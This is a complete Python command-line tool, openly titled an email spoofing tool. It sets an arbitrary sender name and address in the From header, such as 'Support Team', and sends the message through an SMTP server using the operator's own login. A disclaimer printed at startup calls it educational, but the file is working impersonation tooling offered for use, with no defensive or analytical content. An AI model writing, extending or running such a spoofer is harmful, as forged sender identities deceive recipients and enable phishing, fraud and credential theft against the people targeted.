import smtplib
from email.mime.text import MIMEText
from email.header import Header
import argparse
import logging

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(levelname)s: %(message)s')

def send_spoofed_email(sender_name, sender_email, recipient_email, subject, message_body, smtp_server, smtp_port, username, password):
    """Sends a spoofed email."""
    msg = MIMEText(message_body, 'plain', 'utf-8')
    msg['From'] = f"{sender_name} <{sender_email}>"
    msg['To'] = recipient_email
    msg['Subject'] = Header(subject, 'utf-8')

    try:
        logging.info(f"Attempting to connect to SMTP server {smtp_server}:{smtp_port}...")
        server = smtplib.SMTP(smtp_server, smtp_port)
        server.starttls()  # Use TLS encryption
        logging.info("TLS encryption started.")
        server.login(username, password)
        logging.info("Logged in to SMTP server.")

        server.sendmail(sender_email, recipient_email, msg.as_string())
        logging.info(f"[*] Spoofed email sent successfully to {recipient_email} from {sender_email} ({sender_name})")
    except smtplib.SMTPConnectError as e:
        logging.error(f"SMTP Connection Error: Could not connect to the SMTP server. {e}")
    except smtplib.SMTPAuthenticationError as e:
        logging.error(f"SMTP Authentication Error: Invalid username or password. {e}")
    except smtplib.SMTPRecipientsRefused as e:
        logging.error(f"SMTP Recipient Refused Error: The recipient's email address was refused. {e}")
    except smtplib.SMTPSenderRefused as e:
        logging.error(f"SMTP Sender Refused Error: The sender's email address was refused. {e}")
    except smtplib.SMTPDataError as e:
        logging.error(f"SMTP Data Error: An unexpected error occurred during data transfer. {e}")
    except Exception as e:
        logging.error(f"An unexpected error occurred while sending email: {e}")
    finally:
        if 'server' in locals() and server:
            server.quit()
            logging.info("Disconnected from SMTP server.")

if __name__ == "__main__":
    # Legal Warning
    print("--------------------------------------------------------------------")
    print("WARNING: This tool is for educational and ethical hacking purposes ONLY.")
    print("Email spoofing is illegal and can lead to severe legal consequences if performed")
    print("without explicit permission on networks or systems you do not own or have authorization for.")
    print("The developer is not responsible for any misuse or damage caused by this software.")
    print("--------------------------------------------------------------------\n")

    parser = argparse.ArgumentParser(description="Email Spoofing Tool.")
    parser.add_argument("--sender_name", required=True, help="Desired sender name (e.g., 'Support Team').")
    parser.add_argument("--sender_email", required=True, help="Desired sender email (e.g., 'support@example.com').")
    parser.add_argument("--recipient_email", required=True, help="Recipient email address.")
    parser.add_argument("--subject", required=True, help="Email subject.")
    parser.add_argument("--message_body", required=True, help="Email body content.")
    parser.add_argument("--smtp_server", required=True, help="SMTP server address (e.g., 'smtp.gmail.com').")
    parser.add_argument("--smtp_port", type=int, default=587, help="SMTP port (default: 587 for TLS).")
    parser.add_argument("--username", required=True, help="Your actual email for SMTP authentication.")
    parser.add_argument("--password", required=True, help="Your actual password for SMTP authentication.")

    args = parser.parse_args()

    send_spoofed_email(
        sender_name=args.sender_name,
        sender_email=args.sender_email,
        recipient_email=args.recipient_email,
        subject=args.subject,
        message_body=args.message_body,
        smtp_server=args.smtp_server,
        smtp_port=args.smtp_port,
        username=args.username,
        password=args.password
    )